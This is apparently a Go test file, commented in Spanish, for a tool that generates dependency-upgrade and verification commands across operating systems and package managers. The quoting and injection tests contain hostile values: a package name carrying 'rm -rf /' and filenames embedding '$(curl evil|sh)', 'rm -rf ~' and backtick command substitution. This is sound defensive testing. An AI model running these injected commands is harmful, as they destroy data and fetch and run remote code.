package remediation

import (
	"strings"
	"testing"

	"server-analytic/internal/platform"
	rs "server-analytic/pkg/reportschema"
)

func dhost(family string) platform.Host {
	switch family {
	case "windows":
		return platform.Host{OSFamily: "windows"}
	case "darwin":
		return platform.Host{OSFamily: "darwin"}
	case "rhel7":
		return platform.Host{OSFamily: "linux", Distro: platform.Distro{Family: "rhel", ID: "centos", Major: "7"}}
	case "rhel":
		return platform.Host{OSFamily: "linux", Distro: platform.Distro{Family: "rhel", ID: "rocky", Major: "9"}}
	}
	return platform.Host{OSFamily: "linux", Distro: platform.Distro{Family: family}}
}

func cmds(rem *rs.Remediation) []string {
	var out []string
	for _, s := range rem.Steps {
		if s.Command != nil {
			out = append(out, *s.Command)
		}
	}
	return out
}

func joined(rem *rs.Remediation, v *rs.Verification) string {
	var b strings.Builder
	for _, s := range rem.Steps {
		b.WriteString(s.Description + "\n")
		if s.Command != nil {
			b.WriteString(*s.Command + "\n")
		}
		if s.Notes != nil {
			b.WriteString(*s.Notes + "\n")
		}
	}
	if v != nil {
		b.WriteString(v.Description + "\n")
		if v.Command != nil {
			b.WriteString(*v.Command + "\n")
		}
	}
	return b.String()
}

func vcmd(v *rs.Verification) string {
	if v == nil || v.Command == nil {
		return ""
	}
	return *v.Command
}

func comp(origin, name, version, eco string) rs.Component {
	return rs.Component{Name: name, Version: version, Ecosystem: eco, Source: "app", Origin: origin}
}

// T009: comillas por shell.
func TestQuote(t *testing.T) {
	sh := map[string]string{"/home/u/my app": "'/home/u/my app'", "/x/it's": `'/x/it'\''s'`, `/x/$HOME"`: `'/x/$HOME"'`}
	for in, want := range sh {
		if got, ok := QuoteSh(in); !ok || got != want {
			t.Errorf("QuoteSh(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
	ps := map[string]string{`C:\Program Files\App`: `"C:\Program Files\App"`, `C:\a$b`: "\"C:\\a`$b\"", "C:\\a`b\"c": "\"C:\\a``b`\"c\""}
	for in, want := range ps {
		if got, ok := QuotePS(in); !ok || got != want {
			t.Errorf("QuotePS(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
	for _, bad := range []string{"/x/a\nb", "/x/\x1b[0m", "/x/\x7f"} {
		if _, ok := QuoteSh(bad); ok {
			t.Errorf("QuoteSh debe rechazar %q", bad)
		}
		if _, ok := QuotePS(bad); ok {
			t.Errorf("QuotePS debe rechazar %q", bad)
		}
	}
}

// Una ruta con caracteres de control deja el paso sin comando (S5), pero con descripción.
func TestUnquotablePathHasNoCommand(t *testing.T) {
	c := comp(rs.OriginInstalled, "sa-demo-py", "1.0.0", "PyPI")
	c.Env = &rs.DepEnv{Kind: "venv", Root: "/home/u/a\nb", Interpreter: "/home/u/a\nb/bin/python", Scope: "user"}
	rem, v := DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/x/METADATA", Target: "1.1.0"})
	if len(cmds(rem)) != 0 || vcmd(v) != "" {
		t.Fatalf("no debe haber comandos: %v %q", cmds(rem), vcmd(v))
	}
	if rem.Steps[0].Description == "" {
		t.Fatal("el paso conserva la descripción")
	}
	// Nombre que no pasa safeargs.
	c = comp(rs.OriginManifest, "evil;rm -rf /", "1.0.0", "npm")
	c.ProjectDir = "/srv/app"
	rem, _ = DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/srv/app/package-lock.json", Target: "1.1.0"})
	for _, s := range cmds(rem) {
		if strings.Contains(s, "evil") {
			t.Fatalf("nombre inseguro en un comando: %q", s)
		}
	}
}

// T012: contrato §1 (programas compilados).
func TestBinaryOSPackage(t *testing.T) {
	cases := map[string]struct{ cmd, ver string }{
		"debian": {"sudo apt-get update && sudo apt-get install --only-upgrade sa-demo-bin", `dpkg-query -W -f='${Version}\n' sa-demo-bin`},
		"rhel7":  {"sudo yum upgrade sa-demo-bin", "rpm -q sa-demo-bin"},
		"rhel":   {"sudo dnf upgrade sa-demo-bin", "rpm -q sa-demo-bin"},
		"suse":   {"sudo zypper update sa-demo-bin", "rpm -q sa-demo-bin"},
		"alpine": {"sudo apk upgrade sa-demo-bin", "apk info -v sa-demo-bin"},
		"arch":   {"sudo pacman -Syu sa-demo-bin", "pacman -Q sa-demo-bin"},
	}
	for fam, want := range cases {
		c := comp(rs.OriginBinary, "example.com/sademo/lib", "1.0.0", "Go")
		c.Owner = &rs.DepOwner{Kind: rs.OwnerOSPackage, Name: "sa-demo-bin"}
		rem, v := DepRemediation(dhost(fam), DepInput{Comp: c, Path: "/usr/bin/sademo", Target: "1.1.0"})
		got := cmds(rem)
		if len(got) != 1 || got[0] != want.cmd || vcmd(v) != want.ver || !rem.Steps[0].RequiresAdmin {
			t.Errorf("%s: %v / %q", fam, got, vcmd(v))
		}
	}
}

func TestBinaryAppManagers(t *testing.T) {
	cases := []struct {
		fam   string
		owner rs.DepOwner
		cmd   string
		ver   string
		admin bool
	}{
		{"debian", rs.DepOwner{Kind: rs.OwnerSnap, Name: "demo"}, "sudo snap refresh demo", "snap list demo", true},
		{"debian", rs.DepOwner{Kind: rs.OwnerFlatpak, Name: "org.demo.App", Scope: "system"}, "sudo flatpak update org.demo.App", "flatpak info org.demo.App", true},
		{"debian", rs.DepOwner{Kind: rs.OwnerFlatpak, Name: "org.demo.App", Scope: "user"}, "flatpak update --user org.demo.App", "flatpak info --user org.demo.App", false},
		{"darwin", rs.DepOwner{Kind: rs.OwnerHomebrew, Name: "demo"}, "brew upgrade demo", "brew list --versions demo", false},
	}
	for _, c := range cases {
		cp := comp(rs.OriginBinary, "example.com/sademo/lib", "1.0.0", "Go")
		o := c.owner
		cp.Owner = &o
		rem, v := DepRemediation(dhost(c.fam), DepInput{Comp: cp, Path: "/x/demo", Target: "1.1.0"})
		got := cmds(rem)
		if len(got) != 1 || got[0] != c.cmd || vcmd(v) != c.ver || rem.Steps[0].RequiresAdmin != c.admin {
			t.Errorf("%s: %v %q admin=%v", c.owner.Kind, got, vcmd(v), rem.Steps[0].RequiresAdmin)
		}
	}
}

func TestBinarySource(t *testing.T) {
	c := comp(rs.OriginBinary, "example.com/sademo/lib", "1.0.0", "Go")
	c.Owner = &rs.DepOwner{Kind: rs.OwnerSource, Dir: "/home/u/proj-go"}
	rem, v := DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/proj-go/bin/sademo", Target: "1.1.0"})
	got := cmds(rem)
	want := []string{"cd '/home/u/proj-go'", "go get example.com/sademo/lib@v1.1.0 && go mod tidy"}
	if strings.Join(got, "|") != strings.Join(want, "|") {
		t.Fatalf("source: %v", got)
	}
	if vcmd(v) != "go list -m example.com/sademo/lib" || !strings.Contains(joined(rem, v), "Vuelva a compilar") {
		t.Fatalf("source: verificación o paso de compilar: %s", joined(rem, v))
	}
	// stdlib con código en el equipo: compilar con Go <v>.
	c.Name = "stdlib"
	rem, _ = DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/proj-go/bin/sademo", Target: "1.22.5"})
	if !strings.Contains(rem.Steps[0].Description, "Compile con Go 1.22.5 o posterior") {
		t.Fatalf("stdlib: %s", rem.Steps[0].Description)
	}
}

func TestBinaryVendor(t *testing.T) {
	c := comp(rs.OriginBinary, "golang.org/x/crypto", "0.43.0", "Go")
	c.Owner = &rs.DepOwner{Kind: rs.OwnerVendor, Name: "GitKrakenCLI", Dir: "/home/u/.local/share/GitKrakenCLI"}
	rem, v := DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/.local/share/GitKrakenCLI/versions/gk_3_1_79/gk_3_1_79", Target: "0.58.1-0.20261009181718-2f1f834330b2", Dev: true, Hint: "0.58.1"})
	if len(cmds(rem)) != 0 {
		t.Fatalf("vendor no lleva comandos en Linux: %v", cmds(rem))
	}
	all := joined(rem, v)
	for _, want := range []string{"GitKrakenCLI", "Actualícela desde su proveedor o reinstálela; si no la usa, bórrela", "borre las versiones viejas", "use 0.58.1 o posterior", "Vuelva a analizar"} {
		if !strings.Contains(all, want) {
			t.Errorf("falta %q en:\n%s", want, all)
		}
	}
	// Windows con DisplayName: winget opcional.
	c.Owner = &rs.DepOwner{Kind: rs.OwnerVendor, Name: "Demo App", Dir: "/Program Files/Demo"}
	rem, _ = DepRemediation(dhost("windows"), DepInput{Comp: c, Path: "/Program Files/Demo/demo.exe", Target: "0.52.0"})
	if got := cmds(rem); len(got) != 1 || got[0] != `winget upgrade --name "Demo App"` {
		t.Fatalf("winget: %v", got)
	}
	if !strings.Contains(joined(rem, nil), `C:\Program Files\Demo`) {
		t.Fatal("en Windows la carpeta va con ruta de Windows")
	}
}

func TestBinaryCache(t *testing.T) {
	c := comp(rs.OriginBinary, "golang.org/x/sys", "0.1.0", "Go")
	c.Owner = &rs.DepOwner{Kind: rs.OwnerCache, Name: ".pnpm-store", Dir: "/home/u/web/.pnpm-store"}
	rem, v := DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/web/.pnpm-store/v10/files/bf/x-exec", Target: "0.2.0"})
	if len(cmds(rem)) != 0 || !strings.Contains(rem.Steps[0].Description, "no es una aplicación instalada") || v == nil {
		t.Fatalf("caché: %s", joined(rem, v))
	}
	// Programa suelto en ~/go/bin: nota de go install, sin "borre las versiones viejas".
	c.Owner = &rs.DepOwner{Kind: rs.OwnerVendor, Name: "staticcheck", Dir: "/home/u/go/bin/staticcheck"}
	rem, _ = DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/go/bin/staticcheck", Target: "0.2.0"})
	all := joined(rem, nil)
	if strings.Contains(all, "versiones viejas") || !strings.Contains(all, "go install <módulo>@latest") {
		t.Fatalf("go/bin: %s", all)
	}
}

func TestToolchain(t *testing.T) {
	c := comp(rs.OriginToolchain, "golang.org/x/crypto", "0.5.0", "Go")
	c.Owner = &rs.DepOwner{Kind: rs.OwnerToolchain, Name: "Go", Dir: "/home/u/sdk/go1.20.14"}
	rem, v := DepRemediation(dhost("debian"), DepInput{Comp: c, Path: "/home/u/sdk/go1.20.14/src/go.mod", Target: "0.52.0"})
	if len(cmds(rem)) != 0 || !strings.Contains(rem.Steps[0].Description, "instalación de Go en /home/u/sdk/go1.20.14") || v == nil {
		t.Fatalf("toolchain: %s", joined(rem, v))
	}
}

// T019: contrato §2 (paquetes instalados).
func TestInstalledEnvs(t *testing.T) {
	cases := []struct {
		fam   string
		env   rs.DepEnv
		cmd   string
		ver   string
		admin bool
	}{
		{"debian", rs.DepEnv{Kind: "venv", Root: "/home/u/proj/.venv", Interpreter: "/home/u/proj/.venv/bin/python", Scope: "user"},
			"'/home/u/proj/.venv/bin/python' -m pip install --upgrade 'sa-demo-py>=1.1.0'", "'/home/u/proj/.venv/bin/python' -m pip show sa-demo-py", false},
		{"darwin", rs.DepEnv{Kind: "pyenv", Root: "/Users/u/.pyenv/versions/3.13.3", Interpreter: "/Users/u/.pyenv/versions/3.13.3/bin/python", Scope: "user"},
			"'/Users/u/.pyenv/versions/3.13.3/bin/python' -m pip install --upgrade 'sa-demo-py>=1.1.0'", "'/Users/u/.pyenv/versions/3.13.3/bin/python' -m pip show sa-demo-py", false},
		{"debian", rs.DepEnv{Kind: "local", Root: "/usr/local", Interpreter: "/usr/local/bin/python3.12", Scope: "system"},
			"sudo '/usr/local/bin/python3.12' -m pip install --upgrade 'sa-demo-py>=1.1.0'", "'/usr/local/bin/python3.12' -m pip show sa-demo-py", true},
		{"windows", rs.DepEnv{Kind: "venv", Root: "/Users/u/proj/.venv", Interpreter: "/Users/u/proj/.venv/Scripts/python.exe", Scope: "user"},
			`& "C:\Users\u\proj\.venv\Scripts\python.exe" -m pip install --upgrade "sa-demo-py>=1.1.0"`, `& "C:\Users\u\proj\.venv\Scripts\python.exe" -m pip show sa-demo-py`, false},
		{"windows", rs.DepEnv{Kind: "base", Root: "/Program Files/Python312", Interpreter: "/Program Files/Python312/python.exe", Scope: "system"},
			`& "C:\Program Files\Python312\python.exe" -m pip install --upgrade "sa-demo-py>=1.1.0"`, `& "C:\Program Files\Python312\python.exe" -m pip show sa-demo-py`, true},
	}
	for _, c := range cases {
		cp := comp(rs.OriginInstalled, "sa-demo-py", "1.0.0", "PyPI")
		e := c.env
		cp.Env = &e
		rem, v := DepRemediation(dhost(c.fam), DepInput{Comp: cp, Path: c.env.Root + "/x/METADATA", Target: "1.1.0"})
		got := cmds(rem)
		if len(got) != 1 || got[0] != c.cmd || vcmd(v) != c.ver || rem.Steps[0].RequiresAdmin != c.admin {
			t.Errorf("%s %s:\n got %v %q admin=%v\nwant %q %q", c.fam, c.env.Kind, got, vcmd(v), rem.Steps[0].RequiresAdmin, c.cmd, c.ver)
		}
		if strings.Contains(joined(rem, v), "cd ") {
			t.Errorf("%s: no debe haber cd a la carpeta de metadatos", c.env.Kind)
		}
	}
	// Python del sistema: gestor de la distribución y aviso.
	cp := comp(rs.OriginInstalled, "sa-demo-py", "1.0.0", "PyPI")
	cp.Env = &rs.DepEnv{Kind: "system", Root: "/usr/lib/python3/dist-packages", Scope: "system"}
	cp.Owner = &rs.DepOwner{Kind: rs.OwnerOSPackage, Name: "python3-sa-demo"}
	rem, _ := DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/usr/lib/python3/dist-packages/x/METADATA", Target: "1.1.0"})
	if got := cmds(rem); len(got) != 1 || !strings.Contains(got[0], "apt-get install --only-upgrade python3-sa-demo") || !strings.Contains(joined(rem, nil), "No use pip sobre el Python del sistema") {
		t.Fatalf("system: %s", joined(rem, nil))
	}
	// Entorno roto: sin comando.
	cp.Owner = nil
	cp.Env = &rs.DepEnv{Kind: "broken", Root: "/home/u/broken", Scope: "user"}
	cp.ProjectDir = "/home/u/broken"
	rem, _ = DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/home/u/broken/x/METADATA", Target: "1.1.0"})
	if len(cmds(rem)) != 0 || !strings.Contains(rem.Steps[0].Description, "ya no tiene intérprete") {
		t.Fatalf("broken: %s", joined(rem, nil))
	}
}

// T024: contrato §3 (archivos de dependencias).
func TestManifestCommands(t *testing.T) {
	yes, no := true, false
	cases := []struct {
		fam, file, name string
		direct          *bool
		line, py        string
		want            []string
		ver             string
	}{
		{"debian", "package-lock.json", "sa-demo-js", &yes, "", "", []string{"cd '/srv/app'", "npm install sa-demo-js@1.1.0"}, "npm ls sa-demo-js"},
		{"debian", "package-lock.json", "sa-demo-dep", &no, "", "", []string{"cd '/srv/app'", "npm install"}, "npm ls sa-demo-dep"},
		{"debian", "yarn.lock", "sa-demo-js", nil, "", "", []string{"cd '/srv/app'", "yarn add sa-demo-js@1.1.0"}, "yarn why sa-demo-js"},
		{"debian", "yarn.lock", "sa-demo-dep", &no, "", "", []string{"cd '/srv/app'", "yarn install"}, "yarn why sa-demo-dep"},
		{"debian", "pnpm-lock.yaml", "sa-demo-js", &yes, "", "", []string{"cd '/srv/app'", "pnpm update sa-demo-js@1.1.0"}, "pnpm why sa-demo-js"},
		{"debian", "requirements.txt", "sa-demo-py", nil, "sa-demo-py==1.0.0  # pinned", "/srv/app/.venv/bin/python",
			[]string{"cd '/srv/app'", "'/srv/app/.venv/bin/python' -m pip install -r 'requirements.txt'"}, "'/srv/app/.venv/bin/python' -m pip show sa-demo-py"},
		{"debian", "requirements.txt", "sa-demo-py", nil, "", "", []string{"cd '/srv/app'", "python3 -m pip install -r 'requirements.txt'"}, "python3 -m pip show sa-demo-py"},
		{"windows", "requirements.txt", "sa-demo-py", nil, "", "", []string{`Set-Location "C:\srv\app"`, `py -3 -m pip install -r "requirements.txt"`}, "py -3 -m pip show sa-demo-py"},
		{"debian", "poetry.lock", "sa-demo-py", &yes, "", "", []string{"cd '/srv/app'", "poetry add 'sa-demo-py>=1.1.0'"}, "poetry show sa-demo-py"},
		{"windows", "poetry.lock", "sa-demo-py", &yes, "", "", []string{`Set-Location "C:\srv\app"`, `poetry add "sa-demo-py>=1.1.0"`}, "poetry show sa-demo-py"},
		{"debian", "poetry.lock", "sa-demo-py", &no, "", "", []string{"cd '/srv/app'", "poetry update sa-demo-py"}, "poetry show sa-demo-py"},
		{"debian", "Pipfile.lock", "sa-demo-py", &yes, "", "", []string{"cd '/srv/app'", "pipenv install 'sa-demo-py>=1.1.0'"}, "pipenv graph"},
		{"debian", "go.mod", "example.com/sademo/lib", &no, "", "", []string{"cd '/srv/app'", "go get example.com/sademo/lib@v1.1.0 && go mod tidy"}, "go list -m example.com/sademo/lib"},
		{"darwin", "Cargo.lock", "smallvec", nil, "", "", []string{"cd '/srv/app'", "cargo update -p smallvec --precise 1.1.0"}, "cargo tree -i smallvec"},
		{"debian", "Gemfile.lock", "rack", &no, "", "", []string{"cd '/srv/app'", "bundle update rack --conservative"}, "bundle info rack"},
		{"debian", "composer.lock", "guzzlehttp/guzzle", &yes, "", "", []string{"cd '/srv/app'", "composer require guzzlehttp/guzzle:^1.1.0"}, "composer show guzzlehttp/guzzle"},
		{"debian", "composer.lock", "guzzlehttp/psr7", &no, "", "", []string{"cd '/srv/app'", "composer update guzzlehttp/psr7 --with-dependencies"}, "composer show guzzlehttp/psr7"},
		{"windows", "packages.lock.json", "Newtonsoft.Json", nil, "", "", []string{`Set-Location "C:\srv\app"`, "dotnet add package Newtonsoft.Json --version 1.1.0"}, "dotnet list package --include-transitive"},
		{"rhel", "go.mod", "example.com/m", nil, "", "", []string{"cd '/srv/app'", "go get example.com/m@v1.1.0 && go mod tidy"}, "go list -m example.com/m"},
		{"debian", "pom.xml", "org.example:lib", &yes, "", "", []string{"cd '/srv/app'", "mvn versions:use-dep-version -Dincludes=org.example:lib -DdepVersion=1.1.0"}, "mvn dependency:tree -Dincludes=org.example:lib"},
		{"debian", "pubspec.lock", "http", nil, "", "", []string{"cd '/srv/app'", "dart pub upgrade http"}, "dart pub deps"},
	}
	for _, c := range cases {
		cp := comp(rs.OriginManifest, c.name, "1.0.0", "x")
		cp.ProjectDir, cp.Direct = "/srv/app", c.direct
		rem, v := DepRemediation(dhost(c.fam), DepInput{Comp: cp, Path: "/srv/app/" + c.file, Target: "1.1.0", ManifestLine: c.line, ProjectPython: c.py})
		got := cmds(rem)
		if strings.Join(got, "|") != strings.Join(c.want, "|") || vcmd(v) != c.ver {
			t.Errorf("%s %s %s direct=%v:\n got %v %q\nwant %v %q", c.fam, c.file, c.name, c.direct, got, vcmd(v), c.want, c.ver)
		}
		for _, s := range got {
			if strings.Contains(s, "sudo") {
				t.Errorf("%s: nunca sudo en proyectos: %q", c.file, s)
			}
		}
	}
	// requirements.txt muestra la línea actual y la nueva.
	cp := comp(rs.OriginManifest, "sa-demo-py", "1.0.0", "PyPI")
	cp.ProjectDir = "/srv/app"
	rem, _ := DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/srv/app/requirements.txt", Target: "1.1.0", ManifestLine: "sa-demo-py==1.0.0  # pinned"})
	if !strings.Contains(joined(rem, nil), "cambie la línea `sa-demo-py==1.0.0  # pinned` por `sa-demo-py>=1.1.0`") {
		t.Fatalf("requirements: %s", joined(rem, nil))
	}
	// Transitiva de npm: overrides, no se agrega como directa.
	cp = comp(rs.OriginManifest, "sa-demo-dep", "1.0.0", "npm")
	cp.ProjectDir, cp.Direct = "/srv/app", &no
	rem, _ = DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/srv/app/package-lock.json", Target: "1.1.0"})
	all := joined(rem, nil)
	if !strings.Contains(all, `"overrides"`) || strings.Contains(all, "npm install sa-demo-dep") {
		t.Fatalf("transitiva npm: %s", all)
	}
}

// T036: toda combinación tiene verificación.
func TestEveryDepFixHasVerification(t *testing.T) {
	fams := []string{"debian", "rhel", "suse", "alpine", "arch", "darwin", "windows"}
	var inputs []DepInput
	for _, k := range []string{rs.OwnerOSPackage, rs.OwnerSnap, rs.OwnerFlatpak, rs.OwnerHomebrew, rs.OwnerSource, rs.OwnerToolchain, rs.OwnerVendor} {
		c := comp(rs.OriginBinary, "example.com/sademo/lib", "1.0.0", "Go")
		c.Owner = &rs.DepOwner{Kind: k, Name: "demo", Dir: "/opt/demo"}
		inputs = append(inputs, DepInput{Comp: c, Path: "/opt/demo/bin/demo", Target: "1.1.0"})
	}
	for _, k := range []string{"venv", "conda", "pyenv", "framework", "base", "system", "local", "broken"} {
		c := comp(rs.OriginInstalled, "sa-demo-py", "1.0.0", "PyPI")
		c.Env = &rs.DepEnv{Kind: k, Root: "/opt/py", Interpreter: "/opt/py/bin/python", Scope: "user"}
		inputs = append(inputs, DepInput{Comp: c, Path: "/opt/py/x/METADATA", Target: "1.1.0"})
	}
	for _, f := range []string{"package-lock.json", "yarn.lock", "pnpm-lock.yaml", "requirements.txt", "poetry.lock", "Pipfile.lock", "go.mod", "Cargo.lock", "Gemfile.lock", "composer.lock", "packages.lock.json", "pom.xml", "pubspec.lock"} {
		c := comp(rs.OriginManifest, "demo", "1.0.0", "x")
		c.ProjectDir = "/srv/app"
		inputs = append(inputs, DepInput{Comp: c, Path: "/srv/app/" + f, Target: "1.1.0"})
	}
	c := comp(rs.OriginToolchain, "golang.org/x/crypto", "0.5.0", "Go")
	inputs = append(inputs, DepInput{Comp: c, Path: "/opt/go/src/go.mod", Target: "0.52.0"})
	total, withCmd := 0, 0
	for _, fam := range fams {
		for _, in := range inputs {
			rem, v := DepRemediation(dhost(fam), in)
			if rem == nil || len(rem.Steps) == 0 || v == nil || v.Description == "" {
				t.Fatalf("%s %s %s: sin pasos o sin verificación", fam, in.Comp.Origin, in.Path)
			}
			total++
			if v.Command != nil {
				withCmd++
			}
		}
	}
	if total == 0 {
		t.Fatal("sin casos")
	}
	t.Logf("verificación con comando: %d de %d", withCmd, total)
}

// Sin origen, se usa la plantilla general.
func TestNoOriginFallsBack(t *testing.T) {
	if r, v := DepRemediation(dhost("debian"), DepInput{Comp: comp("", "x", "1", "npm")}); r != nil || v != nil {
		t.Fatal("sin origen debe devolver nil")
	}
}

// Revisión de código: el nombre de un requirements*.txt sale del disco analizado y nunca entra
// sin citar a un comando; con metacaracteres de shell, el paso queda sin comando.
func TestRequirementsFileNameIsQuoted(t *testing.T) {
	cp := comp(rs.OriginManifest, "sa-demo-py", "1.0.0", "PyPI")
	cp.ProjectDir = "/srv/app"
	for _, name := range []string{"requirements$(curl evil|sh).txt", "requirements;rm -rf ~.txt", "requirements`id`.txt"} {
		rem, v := DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/srv/app/" + name, Target: "1.1.0"})
		for _, c := range append(cmds(rem), vcmd(v)) {
			if strings.Contains(c, "curl") || strings.Contains(c, "rm -rf") || strings.Contains(c, "`id`") {
				t.Fatalf("%s: nombre de archivo en un comando: %q", name, c)
			}
		}
	}
	rem, _ := DepRemediation(dhost("debian"), DepInput{Comp: cp, Path: "/srv/app/requirements dev.txt", Target: "1.1.0"})
	if got := cmds(rem); len(got) != 2 || got[1] != "python3 -m pip install -r 'requirements dev.txt'" {
		t.Fatalf("nombre con espacio, citado: %v", got)
	}
}

// Revisión de código: Fedora usa dnf como el resto de la familia RPM.
func TestFedoraOSPackage(t *testing.T) {
	c := comp(rs.OriginBinary, "example.com/sademo/lib", "1.0.0", "Go")
	c.Owner = &rs.DepOwner{Kind: rs.OwnerOSPackage, Name: "sa-demo-bin"}
	h := platform.Host{OSFamily: "linux", Distro: platform.Distro{Family: "fedora", ID: "fedora", Major: "40"}}
	rem, v := DepRemediation(h, DepInput{Comp: c, Path: "/usr/bin/sademo", Target: "1.1.0"})
	if got := cmds(rem); len(got) != 1 || got[0] != "sudo dnf upgrade sa-demo-bin" || vcmd(v) != "rpm -q sa-demo-bin" {
		t.Fatalf("fedora: %v %q", got, vcmd(v))
	}
}
